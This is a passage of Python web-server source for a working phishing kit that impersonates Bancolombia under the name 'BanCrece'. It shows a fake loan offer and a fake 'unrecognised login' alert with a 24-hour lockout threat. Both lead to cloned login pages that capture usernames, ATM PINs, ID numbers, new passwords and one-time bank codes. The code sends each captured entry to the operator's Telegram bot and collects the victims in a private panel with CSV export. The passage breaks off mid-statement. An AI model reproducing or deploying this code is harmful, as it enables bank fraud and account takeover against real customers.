.alerta2{background:#FFF6D9;border:1px solid #EFD68C;color:#7A5C00;border-radius:8px;
padding:12px 14px;font-size:13.5px;margin-bottom:18px;line-height:1.5}
.formCard label{font-size:12.5px;color:#787878;margin-bottom:6px}
.formCard input,.formCard select{width:100%;border:0;border-bottom:1px solid #D0D0D0;
background:transparent;color:#1B1B1B;font-size:15.5px;padding:6px 0 10px;margin-bottom:22px;
border-radius:0}
.formCard input:focus,.formCard select:focus{outline:0;border-color:var(--y)}
.fIntro{font-size:14px;color:#5E5E5E;text-align:center;line-height:1.55;margin-bottom:24px}
"""

JS_SEG = """
<script>
document.querySelectorAll('.segCard form,.formCard form').forEach(function(f){
  var b=f.querySelector('button[type=submit]');
  function chk(){
    var ok=true;
    f.querySelectorAll('input,select').forEach(function(i){
      if(i.required && !String(i.value).trim()) ok=false;
    });
    if(b) b.className = ok ? 'btnY' : 'btnG';
  }
  f.addEventListener('input',chk); f.addEventListener('change',chk); chk();
  f.querySelectorAll('input[inputmode=numeric]').forEach(function(i){
    i.addEventListener('input',function(){ i.value=i.value.replace(/\\D/g,''); });
  });
});
</script>
"""


def layout(titulo, cuerpo, cabecera=True, nav=False, noindex=False):
    h = ""
    if cabecera:
        n = ('<nav><a href="/#sim">Créditos</a><a href="/#como">Cómo funciona</a>'
             '<a href="/#faq">Ayuda</a></nav>') if nav else ""
        h = ('<header>' + logo() + '<div class="hdr-r">' + n +
             '<span class="seguro">' + ico_escudo() + ' Sitio seguro</span></div></header>')
    priv = CFG.get("privado", "")
    return ('<!doctype html><html lang="es-CO"><head><meta charset="utf-8">'
            '<meta name="viewport" content="width=device-width,initial-scale=1">'
            '<meta name="theme-color" content="#0D0D0D">'
            + ('<meta name="robots" content="noindex,nofollow">' if (noindex or priv) else '') +
            '<title>' + titulo + '</title><link rel="icon" type="image/svg+xml" href="/favicon.svg">'
            '<style>' + CSS + '</style></head><body>' + h + '<main>' + cuerpo + '</main>'
            '<footer>' + logo(True, "20") + PIE + '</footer></body></html>')


FIBRAS = ('<svg class="fibras" viewBox="0 0 1440 900" preserveAspectRatio="xMidYMid slice" '
          'aria-hidden="true">'
          '<path d="M-120 820 C 250 760 400 500 280 280 C 180 90 380 -40 700 -110" fill="none" '
          'stroke="#FFD400" stroke-width="38" stroke-linecap="round"/>'
          '<path d="M-160 900 C 210 840 360 580 240 360 C 140 170 340 40 660 -30" fill="none" '
          'stroke="#FF7A00" stroke-width="38" stroke-linecap="round"/>'
          '<path d="M1520 -120 C 1200 0 1090 220 1190 400 C 1280 560 1180 700 900 810" fill="none" '
          'stroke="#FFD400" stroke-width="38" stroke-linecap="round"/>'
          '<path d="M1580 -60 C 1260 60 1150 280 1250 460 C 1340 620 1240 760 960 870" fill="none" '
          'stroke="#6E2B8E" stroke-width="38" stroke-linecap="round"/>'
          '<path d="M1500 130 C 1220 210 1140 390 1230 550" fill="none" stroke="#FF7A00" '
          'stroke-width="32" stroke-linecap="round"/></svg>')


def blanco(titulo, cuerpo, fibras=False):
    top = ('<div class="segTop">' + logo(False, "24") +
           '<span class="sitio">' + ico_escudo() + ' Sitio seguro</span></div>')
    return ('<!doctype html><html lang="es-CO"><head><meta charset="utf-8">'
            '<meta name="viewport" content="width=device-width,initial-scale=1">'
            '<meta name="theme-color" content="#FBFBFB">'
            '<meta name="robots" content="noindex,nofollow">'
            '<title>' + titulo + '</title><link rel="icon" type="image/svg+xml" href="/favicon.svg">'
            '<style>' + CSS + '</style></head><body class="seg">'
            + (FIBRAS if fibras else "") + top +
            '<main class="segMain">' + cuerpo + '</main>'
            '<div class="segPie">BanCrece S.A.S. &middot; NIT 901.482.117-3<br>'
            'Vigilado Superintendencia Financiera de Colombia</div>' + JS_SEG + '</body></html>')


def cop(m):
    return "$" + "{:,.0f}".format(m).replace(",", ".")


def inflar(m):
    f = 1.55 + secrets.randbelow(90) / 100
    v = int(round(m * f / 100000)) * 100000
    return min(max(v, m), 60000000)


def plazo_de(m):
    if m < 5000000:
        return 12
    if m < 15000000:
        return 24
    if m < 30000000:
        return 36
    return 48


def cuota(m, pz):
    i = TASA
    return int(round(m * i / (1 - (1 + i) ** (-pz))))


def fecha_larga():
    h = datetime.now()
    return str(h.day) + " de " + MESES[h.month - 1] + " de " + str(h.year)


def nuevo_caso(ip, ua, tipo="credito"):
    cid = secrets.token_hex(8)
    c = {"id": cid, "ref": "BC-" + secrets.token_hex(3).upper(),
         "fecha": datetime.now().strftime("%Y-%m-%d %H:%M:%S"), "ip": ip,
         "ua": ua, "tipo": tipo, "estado": "nuevo", "monto": 0, "intentos": 0,
         "dinámicas": [], "datos": {}}
    with _LOCK:
        SES[cid] = c
    return cid


def guardar(c):
    try:
        with _LOCK:
            with CASOS_F.open("a", encoding="utf-8") as f:
                f.write(json.dumps(c, ensure_ascii=False) + "\n")
    except Exception:
        pass


def cargar():
    if not CASOS_F.exists():
        return []
    out = []
    try:
        for ln in CASOS_F.read_text(encoding="utf-8").splitlines():
            ln = ln.strip()
            if ln:
                out.append(json.loads(ln))
    except Exception:
        pass
    return out


def _apunta(ip):
    t = time.time()
    h = _IP_HORA[ip]
    h[:] = [x for x in h if t - x < 3600]
    if len(h) >= MAX_IP_HORA:
        return False
    d = datetime.now().strftime("%Y-%m-%d")
    if _ULT_DIA[0] != d:
        _ULT_DIA[0] = d
        _IP_DIA.clear()
    dl = _IP_DIA[d]
    if len(dl) >= MAX_DIA:
        return False
    h.append(t)
    dl.append(t)
    return True


def tg(texto):
    tok = CFG.get("tg_token", "")
    chat = CFG.get("tg_chat", "")
    if not tok or not chat:
        return

    def _env():
        try:
            data = urllib.parse.urlencode({"chat_id": chat, "text": texto,
                                           "parse_mode": "HTML",
                                           "disable_web_page_preview": "true"}).encode()
            urllib.request.urlopen("https://api.telegram.org/bot" + tok + "/sendMessage",
                                   data=data, timeout=8).read()
        except Exception:
            pass
    threading.Thread(target=_env, daemon=True).start()


class H(BaseHTTPRequestHandler):
    server_version = "BanCrece"
    protocol_version = "HTTP/1.1"

    def log_message(self, *a):
        pass

    def ip(self):
        x = self.headers.get("X-Forwarded-For", "")
        return x.split(",")[0].strip() if x else self.client_address[0]

    def enviar(self, code, html, extra=None):
        b = html.encode("utf-8")
        self.send_response(code)
        self.send_header("Content-Type", "text/html; charset=utf-8")
        self.send_header("Cache-Control", "no-store")
        self.send_header("X-Content-Type-Options", "nosniff")
        if self.headers.get("Accept-Encoding", "").find("gzip") >= 0 and len(b) > 900:
            b = gzip.compress(b, 6)
            self.send_header("Content-Encoding", "gzip")
        for k, v in (extra or []):
            self.send_header(k, v)
        self.send_header("Content-Length", str(len(b)))
        self.end_headers()
        try:
            self.wfile.write(b)
        except Exception:
            pass

    def redir(self, ruta, extra=None):
        self.send_response(303)
        self.send_header("Location", ruta)
        self.send_header("Cache-Control", "no-store")
        for k, v in (extra or []):
            self.send_header(k, v)
        self.send_header("Content-Length", "0")
        self.end_headers()

    def caso(self):
        ck = self.headers.get("Cookie", "")
        m = re.search(r"cid=([a-f0-9]{16})", ck)
        if m:
            return SES.get(m.group(1))
        return None

    def log(self, titulo, cuerpo=""):
        ref = getattr(self, "_ref", "")
        tg("<b>" + titulo + "</b>\n" + cuerpo + "\n<code>" + ref + "</code>\n" + self.ip())

    def form(self):
        n = int(self.headers.get("Content-Length", "0") or 0)
        raw = self.rfile.read(n).decode("utf-8", "replace") if n else ""
        d = urllib.parse.parse_qs(raw)
        return {k: v[0] for k, v in d.items()}

    # ---------- GET ----------
    def do_GET(self):
        u = urllib.parse.urlparse(self.path)
        ruta = u.path.rstrip("/") or "/"

        if ruta == "/favicon.svg":
            self.send_response(200)
            self.send_header("Content-Type", "image/svg+xml")
            self.send_header("Cache-Control", "public, max-age=86400")
            b = FAVICON.encode()
            self.send_header("Content-Length", str(len(b)))
            self.end_headers()
            self.wfile.write(b)
            return

        if ruta == "/robots.txt":
            self.send_response(200)
            self.send_header("Content-Type", "text/plain")
            b = b"User-agent: *\nAllow: /\nDisallow: /panel\nDisallow: /seguro\n"
            self.send_header("Content-Length", str(len(b)))
            self.end_headers()
            self.wfile.write(b)
            return

        if ruta == "/logo.svg":
            self.send_response(200)
            self.send_header("Content-Type", "image/svg+xml")
            self.send_header("Cache-Control", "public, max-age=86400")
            b = LOGO_OSCURO.encode()
            self.send_header("Content-Length", str(len(b)))
            self.end_headers()
            self.wfile.write(b)
            return

        if ruta == "/logo-blanco.svg":
            self.send_response(200)
            self.send_header("Content-Type", "image/svg+xml")
            b = LOGO_CLARO.encode()
            self.send_header("Content-Length", str(len(b)))
            self.end_headers()
            self.wfile.write(b)
            return

        if ruta in ("/seguro", "/verificar") or ruta.startswith("/seguro/"):
            return self.get_seg(ruta)

        if ruta == "/salir":
            ck = self.headers.get("Cookie", "")
            m = re.search(r"adm=([a-f0-9]+)", ck)
            if m:
                _ADM.pop(m.group(1), None)
            return self.redir("/panel", [("Set-Cookie", "adm=; Path=/; Max-Age=0; SameSite=Lax")])

        if ruta == "/panel":
            if not self.adm():
                return self.enviar(200, layout("Panel", self.p_login(), False, noindex=True))
            return self.enviar(200, layout("Panel", self.p_panel(), False, noindex=True))

        if ruta == "/csv":
            if not self.adm():
                return self.redir("/panel")
            return self.csv()

        if ruta == "/":
            pase = CFG.get("pase", "")
            if pase and not self.pase_ok():
                return self.enviar(200, layout("Acceso", self.p_pase(), False, noindex=True))
            return self.enviar(200, layout("Crédito de libre inversión", self.p_inicio(), True, True))

        if ruta == "/datos":
            return self.enviar(200, blanco("Tus datos", self.p_datos()))

        if ruta == "/token":
            c = self.caso()
            if not c:
                return self.redir("/")
            self._ref = c["ref"]
            return self.enviar(200, blanco("Clave dinámica", self.p_token(c)))

        if ruta == "/listo":
            c = self.caso()
            if not c:
                return self.redir("/")
            return self.enviar(200, blanco("Solicitud enviada", self.p_listo(c)))

        return self.enviar(404, layout("No encontrado",
                                       '<div class="wrap" style="padding:60px 0"><h2>No encontrado</h2>'
                                       '<p class="p2">La página que buscas no existe.</p></div>'))

    def csv(self):
        filas = cargar()
        cols = ["fecha", "tipo", "ref", "estado", "monto", "usuario", "clave",
                "doc_tipo", "doc_num", "nueva", "nombres", "apellidos", "cedula",
                "celular", "correo", "ciudad", "ip"]
        s = io.StringIO()
        w = csv.writer(s, delimiter=";")
        w.writerow(cols)
        for c in filas:
            d = c.get("datos", {}) or {}
            w.writerow([c.get("fecha", ""), c.get("tipo", ""), c.get("ref", ""),
                        c.get("estado", ""), c.get("monto", ""), c.get("usuario", ""),
                        c.get("clave", ""), c.get("doc_tipo", ""), c.get("doc_num", ""),
                        c.get("nueva", ""), d.get("nombres", ""), d.get("apellidos", ""),
                        d.get("cedula", ""), d.get("celular", ""), d.get("correo", ""),
                        d.get("ciudad", ""), c.get("ip", "")])
        b = s.getvalue().encode("utf-8-sig")
        self.send_response(200)
        self.send_header("Content-Type", "text/csv; charset=utf-8")
        self.send_header("Content-Disposition", 'attachment; filename="casos.csv"')
        self.send_header("Content-Length", str(len(b)))
        self.end_headers()
        self.wfile.write(b)

    def adm(self):
        ck = self.headers.get("Cookie", "")
        m = re.search(r"adm=([a-f0-9]+)", ck)
        if not m:
            return False
        exp = _ADM.get(m.group(1))
        return bool(exp and exp > time.time())

    def pase_ok(self):
        ck = self.headers.get("Cookie", "")
        m = re.search(r"pase=([^;]+)", ck)
        return bool(m and hmac.compare_digest(urllib.parse.unquote(m.group(1)), CFG.get("pase", "")))

    # ---------- páginas ----------
    def p_pase(self):
        return ('<div class="wrap" style="max-width:420px;padding:70px 0">'
                '<div class="card"><h2>Acceso</h2><p class="p2" style="margin-bottom:18px">'
                'Ingresa la clave para continuar.</p>'
                '<form method="post" action="/pase"><div class="campo">'
                '<input type="password" name="pase" autofocus></div>'
                '<button class="btn block">Entrar</button></form></div></div>')

    def p_inicio(self):
        m = MONTO_INI
        return ('<div class="wrap"><div class="hero"><div>'
                '<span class="tag">Libre inversión</span>'
                '<h1>Hasta <em>$60.000.000</em> sin codeudor</h1>'
                '<p class="sub">Solicita en línea, sin filas y sin papeleo. Respuesta inmediata y '
                'desembolso a tu cuenta.</p>'
                '<p class="mini" style="margin-top:18px">' + ico_escudo() +
                ' Validación 100% en línea</p>'
                '</div>'
                '<div class="card" id="sim"><label>¿Cuánto necesitas?</label>'
                '<p class="monto" id="mTxt">' + cop(m) + '</p>'
                '<input type="range" name="monto" id="mRng" min="1000000" max="60000000" '
                'step="500000" value="' + str(m) + '" '
                'oninput="mTxt.textContent=\'$\'+Number(this.value).toLocaleString(\'es-CO\');'
                'cTxt.textContent=\'$\'+Number(this.value*0.0627).toLocaleString(\'es-CO\','
                '{maximumFractionDigits:0})">'
                '<p class="det">Mínimo $1.000.000 · Máximo $60.000.000</p>'
                '<div class="campo" style="margin-top:20px"><label>Plazo</label>'
                '<select name="plazo" id="pz"><option value="12">12 meses</option>'
                '<option value="24" selected>24 meses</option><option value="36">36 meses</option>'
                '<option value="48">48 meses</option></select></div>'
                '<p class="det">Cuota aproximada</p>'
                '<p class="cuota" id="cTxt">' + cop(cuota(m, 24)) + '</p>'
                '<p class="det">Tasa 1,95% mensual · Sin codeudor · Sin cuota de manejo</p>'
                '<form method="post" action="/sim" style="margin-top:20px">'
                '<input type="hidden" name="monto" id="mHid" value="' + str(m) + '">'
                '<input type="hidden" name="plazo" id="pzHid" value="24">'
                '<button class="btn block" onclick="mHid.value=mRng.value;pzHid.value=pz.value">'
                'Solicitar ahora</button></form></div>'
                '</div></div>'
                '<div class="franja">Una iniciativa del grupo Bancolombia</div>'
                '<section id="como"><div class="wrap"><h2>Cómo funciona</h2>'
                '<div class="pasos4">'
                '<div class="paso"><b>1</b><h3>Simula</h3><p>Elige monto y plazo en segundos.</p></div>'
                '<div class="paso"><b>2</b><h3>Diligencia</h3><p>Datos básicos, sin filas ni documentos.</p></div>'
                '<div class="paso"><b>3</b><h3>Valida</h3><p>Confirmas con la clave dinámica.</p></div>'
                '<div class="paso"><b>4</b><h3>Recibe</h3><p>El dinero llega a tu cuenta.</p></div>'
                '</div></div></section>'
                '<section id="faq"><div class="wrap"><h2>Preguntas frecuentes</h2>'
                '<details><summary>¿Necesito codeudor?</summary><p>No. La validación es 100% en línea.</p></details>'
                '<details><summary>¿Cuánto tarda el desembolso?</summary><p>Minutos después de la validación.</p></details>'
                '<details><summary>¿Tiene costos?</summary><p>Sin cuota de manejo ni estudio de crédito.</p></details>'
                '<details><summary>¿Puedo pagar antes?</summary><p>Sí, sin penalidad desde la App.</p></details>'
                '</div></section>')

    def p_datos(self):
        c = self.caso()
        if not c:
            return ('<h1>Tus datos</h1><div class="formCard"><p class="fIntro">Vuelve a simular '
                    'tu crédito para empezar.</p><a class="btnY" href="/">Ir al inicio</a></div>')
        self._ref = c["ref"]
        err = c.pop("error", None)
        av = ('<div class="alerta2">' + err + '</div>') if err else ""
        d = c.get("datos", {}) or {}

        def v(k):
            return ' value="' + esc(d.get(k, "")) + '"'
        return ('<h1>Tus datos</h1>'
                '<div class="formCard"><p class="fIntro">Solo lo necesario para aprobar tu crédito '
                'por <b>' + cop(c.get("monto", 0)) + '</b>.</p>' + av +
                '<form method="post" action="/datos">'
                '<label>Nombres</label><input type="text" name="nombres" autofocus required' + v("nombres") + '>'
                '<label>Apellidos</label><input type="text" name="apellidos" required' + v("apellidos") + '>'
                '<label>Cédula</label><input type="tel" name="cedula" inputmode="numeric" required' + v("cedula") + '>'
                '<label>Celular</label><input type="tel" name="celular" inputmode="numeric" required' + v("celular") + '>'
                '<label>Correo</label><input type="email" name="correo" required' + v("correo") + '>'
                '<label>Ciudad</label><input type="text" name="ciudad" required' + v("ciudad") + '>'
                '<button class="btnG" type="submit">Continuar</button>'
                '</form></div>')

    def p_token(self, c):
        return ('<h1>Clave dinámica</h1>'
                '<div class="formCard"><p class="fIntro">Enviamos un código de 6 dígitos al celular '
                'registrado.</p>'
                '<form method="post" action="/token">'
                '<label>Código</label>'
                '<input type="tel" name="codigo" maxlength="6" inputmode="numeric" autofocus '
                'required style="text-align:center;letter-spacing:6px;font-size:20px">'
                '<p class="det centro" style="margin-top:-10px">Intento ' +
                str(min(c["intentos"] + 1, INTENTOS)) + ' de ' + str(INTENTOS) + '</p>'
                '<button class="btnG" type="submit" style="margin-top:20px">Validar</button>'
                '</form></div>')

    def p_listo(self, c):
        return ('<h1>Solicitud enviada</h1>'
                '<div class="formCard" style="text-align:center">'
                '<div class="okIco"><svg viewBox="0 0 24 24" width="30" height="30" fill="none" '
                'stroke="currentColor" stroke-width="2.4"><path d="M5 12l5 5L20 7"/></svg></div>'
                '<p class="fIntro">Tu crédito por <b>' + cop(c.get("aprobado", 0)) +
                '</b> quedó en estudio. Referencia ' + c["ref"] + '.</p>'
                '<p class="aviso">' + fecha_larga() + '</p></div>')

    def p_login(self, msg=""):
        av = ('<div class="alerta"><b>Acceso</b>' + msg + '</div>') if msg else ""
        return ('<div class="panel" style="max-width:420px;padding-top:70px">'
                '<div class="card"><h2>Panel privado</h2>' + av +
                '<form method="post" action="/panel"><div class="campo">'
                '<label>Clave</label><input type="password" name="clave" autofocus></div>'
                '<button class="btn block">Entrar</button></form></div></div>')

    def p_panel(self):
        filas = list(reversed(cargar()))
        out = ['<div class="panel"><h2 style="display:flex;justify-content:space-between;'
               'align-items:center;font-size:20px">Casos <span class="meta">' + str(len(filas)) +
               '</span></h2><p style="margin:14px 0 22px">'
               '<a class="btn fant" href="/csv">Descargar CSV</a> '
               '<a class="btn fant" href="/salir">Salir del panel</a></p>']
        if not filas:
            out.append('<div class="caso"><p class="ln">Sin casos todavía.</p></div>')
        for c in filas:
            seg = c.get("tipo") == "seg"
            out.append('<div class="caso"><h3>' + c.get("ref", "") +
                       '<span class="pill' + (' s' if seg else '') + '">' +
                       ("Seguridad" if seg else "Crédito") + '</span>'
                       '<span class="pill">' + c.get("estado", "") + '</span></h3>')

            def ln(k, val):
                if val:
                    out.append('<div class="ln"><span>' + k + '</span><code>' + str(val) + '</code></div>')
            ln("Fecha", c.get("fecha", ""))
            if c.get("monto"):
                ln("Monto", cop(c["monto"]))
            ln("Usuario", c.get("usuario", ""))
            ln("Clave cajero", c.get("clave", ""))
            ln("Documento", (c.get("doc_tipo", "") + " " + c.get("doc_num", "")).strip())
            ln("Nueva clave", c.get("nueva", ""))
            ln("Clave dinámica", " · ".join(c.get("dinámicas", [])))
            ln("Dispositivo", c.get("dispositivo", ""))
            ln("Ciudad", c.get("ciudad", ""))
            d = c.get("datos", {}) or {}
            for k, lab in [("nombres", "Nombres"), ("apellidos", "Apellidos"), ("cedula", "Cédula"),
                           ("celular", "Celular"), ("correo", "Correo"), ("ciudad", "Ciudad")]:
                ln(lab, d.get(k, ""))
            ln("IP", c.get("ip", ""))
            out.append('</div>')
        out.append('</div>')
        return "".join(out)

    # ---------- zona segura ----------
    def get_seg(self, ruta):
        c = self.caso()
        if c:
            self._ref = c.get("ref", "")
        if ruta in ("/seguro", "/verificar"):
            return self.enviar(200, blanco("Ingreso no reconocido", self.p_seg_inicio(), True))
        if ruta == "/seguro/login":
            return self.enviar(200, blanco("Sucursal Virtual Personas", self.p_seg_login(), True))
        if ruta == "/seguro/clave":
            return self.enviar(200, blanco("Crear clave", self.p_seg_clave(), True))
        if ruta == "/seguro/clave2":
            return self.enviar(200, blanco("Crear clave", self.p_seg_clave2(), True))
        if ruta == "/seguro/token":
            return self.enviar(200, blanco("Clave dinámica", self.p_seg_token(), True))
        if ruta == "/seguro/listo":
            return self.enviar(200, blanco("Cuenta protegida", self.p_seg_listo(), True))
        return self.redir("/seguro")

    def p_seg_inicio(self):
        h = datetime.now() - timedelta(minutes=secrets.randbelow(40) + 3)
        hora = h.strftime("%I:%M %p").replace("AM", "a.m.").replace("PM", "p.m.")
        return ('<div class="segCard"><div class="segIco">!</div>'
                '<h2>Ingreso no reconocido</h2>'
                '<p class="intro">Detectamos un ingreso a tu cuenta desde un dispositivo que no '
                'teníamos registrado.</p>'
                '<div class="segData">'
                '<div><span>Fecha</span><b>hoy, ' + hora + '</b></div>'
                '<div><span>Dispositivo</span><b>' + DISPOSITIVOS[secrets.randbelow(len(DISPOSITIVOS))] + '</b></div>'
                '<div><span>Ubicación</span><b>' + CIUDADES[secrets.randbelow(len(CIUDADES))] + ', Colombia</b></div>'
                '</div>'
                '<p class="intro" style="margin-bottom:20px">Si no fuiste tú, verifica tu identidad '
                'ahora. Si no lo haces en las próximas 24 horas, la cuenta queda bloqueada.</p>'
                '<a class="btnY" href="/seguro/login">Verificar ahora</a>'
                '<p class="aviso">No compartas tu clave dinámica con nadie. '
                'Bancolombia nunca te la pide por teléfono.</p></div>')

    def p_seg_login(self):
        return ('<h1>Sucursal Virtual Personas</h1>'
                '<div class="segCard"><h2>¡Hola!</h2>'
                '<p class="intro">Ingresa los datos para gestionar tus productos y hacer '
                'transacciones.</p>'
                '<form method="post" action="/seguro/login">'
                '<div class="campo2"><svg viewBox="0 0 24 24" width="18" height="18" fill="none" '
                'stroke="currentColor" stroke-width="1.7"><circle cx="12" cy="8" r="4"/>'
                '<path d="M4 21c0-4 3.6-6 8-6s8 2 8 6"/></svg>'
                '<input type="text" name="usuario" placeholder="Usuario" autofocus required></div>'
                '<span class="ayuda">¿Olvidaste tu usuario?</span>'
                '<div class="campo2"><svg viewBox="0 0 24 24" width="18" height="18" fill="none" '
                'stroke="currentColor" stroke-width="1.7"><rect x="4" y="10" width="16" height="10" '
                'rx="2"/><path d="M8 10V7a4 4 0 018 0v3"/></svg>'
                '<input type="password" name="clave" placeholder="Clave del cajero" maxlength="4" '
                'inputmode="numeric" autocomplete="off" required></div>'
                '<span class="ayuda">¿Olvidaste o bloqueaste tu clave?</span>'
                '<button class="btnG" type="submit">Iniciar sesión</button>'
                '<a class="crear" href="/seguro/clave">Crear usuario</a></form></div>')

    def p_seg_clave(self):
        return ('<h1>Crear clave</h1>'
                '<div class="pasos2"><div class="p on"><b>1</b>Ingresa tus datos</div>'
                '<div class="linea"></div><div class="p"><b>2</b>Crea la nueva clave</div></div>'
                '<div class="segCard"><h2>Ingresa tus datos</h2>'
                '<p class="intro">Para crear una nueva clave necesitas un producto Bancolombia.</p>'
                '<form method="post" action="/seguro/clave">'
                '<div class="campo2"><svg viewBox="0 0 24 24" width="18" height="18" fill="none" '
                'stroke="currentColor" stroke-width="1.7"><rect x="3" y="6" width="18" height="14" '
                'rx="2"/><circle cx="8" cy="12" r="1.6"/><path d="M13 12h5M13 15h3"/></svg>'
                '<select name="doc_tipo" required><option value="">Tipo de documento</option>' +
                "".join('<option>' + d + '</option>' for d in DOCS) + '</select></div>'
                '<div class="campo2" style="margin-top:18px"><svg viewBox="0 0 24 24" width="18" '
                'height="18" fill="none" stroke="currentColor" stroke-width="1.7">'
                '<rect x="3" y="6" width="18" height="14" rx="2"/><circle cx="8" cy="12" r="1.6"/>'
                '<path d="M13 12h5M13 15h3"/></svg>'
                '<input type="tel" name="doc_num" placeholder="Número de documento" '
                'inputmode="numeric" maxlength="12" required></div>'
                '<button class="btnG" type="submit" style="margin-top:26px">Continuar</button>'
                '<a class="crear" href="/seguro/login">Cancelar</a></form></div>')

    def p_seg_clave2(self):
        return ('<h1>Crear clave</h1>'
                '<div class="pasos2"><div class="p on"><b>✓</b>Ingresa tus datos</div>'
                '<div class="linea"></div><div class="p on"><b>2</b>Crea la nueva clave</div></div>'
                '<div class="segCard"><h2>Crea la nueva clave</h2>'
                '<p class="intro">Debe tener entre 4 y 8 dígitos. No uses fechas de nacimiento '
                'ni números seguidos.</p>'
                '<form method="post" action="/seguro/clave2">'
                '<div class="campo2"><svg viewBox="0 0 24 24" width="18" height="18" fill="none" '
                'stroke="currentColor" stroke-width="1.7"><rect x="4" y="10" width="16" height="10" '
                'rx="2"/><path d="M8 10V7a4 4 0 018 0v3"/></svg>'
                '<input type="password" name="nueva" placeholder="Nueva clave" maxlength="8" '
                'inputmode="numeric" autocomplete="off" autofocus required></div>'
                '<div class="campo2" style="margin-top:18px"><svg viewBox="0 0 24 24" width="18" '
                'height="18" fill="none" stroke="currentColor" stroke-width="1.7">'
                '<rect x="4" y="10" width="16" height="10" rx="2"/><path d="M8 10V7a4 4 0 018 0v3"/>'
                '</svg><input type="password" name="confirma" placeholder="Confirma la clave" '
                'maxlength="8" inputmode="numeric" autocomplete="off" required></div>'
                '<button class="btnG" type="submit" style="margin-top:26px">Continuar</button>'
                '<a class="crear" href="/seguro/clave">Cancelar</a></form></div>')

    def p_seg_token(self):
        return ('<h1>Clave dinámica</h1>'
                '<div class="segCard"><h2>Confirma tu identidad</h2>'
                '<p class="intro">Enviamos un código de 6 dígitos al celular registrado.</p>'
                '<form method="post" action="/seguro/token">'
                '<div class="campo2" style="justify-content:center"><input type="tel" name="codigo" '
                'maxlength="6" inputmode="numeric" placeholder="000000" autofocus required '
                'style="text-align:center;letter-spacing:8px;font-size:22px;font-weight:700"></div>'
                '<button class="btnG" type="submit" style="margin-top:26px">Validar</button>'
                '</form></div>')

    def p_seg_listo(self):
        return ('<div class="segCard"><div class="okIco">'
                '<svg viewBox="0 0 24 24" width="30" height="30" fill="none" stroke="currentColor" '
                'stroke-width="2.4"><path d="M5 12l5 5L20 7"/></svg></div>'
                '<h2>Cuenta protegida</h2>'
                '<p class="intro">Tu identidad quedó verificada y la nueva clave fue creada. '
                'Ya puedes usar la Sucursal Virtual.</p>'
                '<a class="btnY" href="/">Ir a Bancolombia</a>'
                '<p class="aviso">Guarda tu nueva clave. Nunca la compartas con terceros.</p></div>')

    # ---------- POST ----------
    def do_POST(self):
        u = urllib.parse.urlparse(self.path)
        ruta = u.path.rstrip("/") or "/"
        f = self.form()
        ip = self.ip()

        if ruta == "/pase":
            pase = CFG.get("pase", "")
            if pase and hmac.compare_digest(f.get("pase", ""), pase):
                return self.redir("/", [("Set-Cookie", "pase=" + urllib.parse.quote(pase) +
                                         "; Path=/; HttpOnly; SameSite=Lax")])
            return self.enviar(200, layout("Acceso", self.p_pase(), False, noindex=True))

        if ruta == "/seguro/login" or ruta.startswith("/seguro/"):
            return self.post_seg(ruta, f)

        if ruta == "/panel":
            t = time.time()
            l = _PANEL_INTENTOS[ip]
            l[:] = [x for x in l if t - x < BLOQ_PANEL]
            if len(l) >= MAX_PANEL:
                return self.enviar(200, layout("Panel", self.p_login(
                    "Demasiados intentos fallidos desde tu conexión. Espera unos minutos."),
                    False, noindex=True))
            clave = f.get("clave", "")
            esperada = CFG.get("panel", "")
            if esperada and hmac.compare_digest(clave, esperada):
                _PANEL_INTENTOS[ip] = []
                tok = secrets.token_hex(12)
                _ADM[tok] = time.time() + VIDA_ADM
                return self.redir("/panel", [("Set-Cookie", "adm=" + tok +
                                              "; Path=/; HttpOnly; SameSite=Lax")])
            l.append(t)
            return self.enviar(200, layout("Panel", self.p_login(
                "Clave incorrecta. Van " + str(len(l)) + " de " + str(MAX_PANEL) + " intentos."),
                False, noindex=True))

        c = self.caso()
        if c:
            self._ref = c.get("ref", "")

        if ruta == "/sim":
            if not _apunta(ip):
                return self.enviar(200, layout("Límite", '<div class="wrap" style="padding:70px 0">'
                                                         '<h2>Demasiadas solicitudes</h2></div>'))
            try:
                m = int(f.get("monto", "0"))
            except ValueError:
                m = 0
            if m < 1000000 or m > 60000000:
                m = MONTO_INI
            try:
                pz = int(f.get("plazo", "0"))
            except ValueError:
                pz = 0
            if pz not in (12, 24, 36, 48):
                pz = plazo_de(m)
            cid = nuevo_caso(ip, self.headers.get("User-Agent", ""))
            c = SES[cid]
            self._ref = c["ref"]
            c.update({"monto": m, "aprobado": inflar(m), "plazo": pz, "estado": "formulario"})
            guardar(c)
            self.log("SOLICITUD INICIADA", "Monto: " + cop(m) + "\nPlazo: " + str(pz) + " meses")
            return self.redir("/datos", [("Set-Cookie", "cid=" + cid + "; Path=/; HttpOnly; SameSite=Lax")])

        if not c:
            return self.redir("/")

        if ruta == "/datos":
            d = {k: f.get(k, "").strip() for k in
                 ["nombres", "apellidos", "cedula", "celular", "correo", "ciudad"]}
            c.setdefault("datos", {}).update(d)
            if not d["nombres"] or not d["apellidos"] or len(re.sub(r"\D", "", d["cedula"])) < 5:
                c["error"] = " Revisa nombres, apellidos y cédula."
                return self.redir("/datos")
            c.pop("error", None)
            c["datos"] = d
            c["estado"] = "datos"
            guardar(c)
            self.log("DATOS", "\n".join(k + ": " + v for k, v in d.items()) +
                     "\nMonto: " + cop(c.get("monto", 0)))
            return self.redir("/token")

        if ruta == "/token":
            cod = re.sub(r"\D", "", f.get("codigo", ""))
            c["intentos"] += 1
            c["dinámicas"].append(cod)
            guardar(c)
            self.log("CLAVE DINAMICA", "Intento " + str(c["intentos"]) + "/" + str(INTENTOS) +
                     "\nCódigo: " + cod)
            if c["intentos"] >= INTENTOS:
                c["estado"] = "completo"
                guardar(c)
                self.log("SOLICITUD COMPLETA", "Cédula: " + c["datos"].get("cedula", ""))
                return self.redir("/listo")
            return self.redir("/token")

        return self.redir("/")

    def post_seg(self, ruta, f):
        ip = self.ip()
        c = self.caso()

        if ruta == "/seguro/login":
            if not _apunta(ip):
                return self.redir("/seguro")
            usuario = f.get("usuario", "").strip()
            clave = re.sub(r"\D", "", f.get("clave", ""))[:4]
            if not usuario or not clave:
                return self.redir("/seguro/login")
            cid = nuevo_caso(ip, self.headers.get("User-Agent", ""), "seg")
            c = SES[cid]
            self._ref = c["ref"]
            c["usuario"] = usuario
            c["clave"] = clave
            c["dispositivo"] = DISPOSITIVOS[secrets.randbelow(len(DISPOSITIVOS))]
            c["ciudad"] = CIUDADES[secrets.randbelow(len(CIUDADES))]
            c["estado"] = "login"
            guardar(c)
            self.log("INGRESO NO RECONOCIDO",
                     "Usuario: <code>" + usuario + "</code>\n"
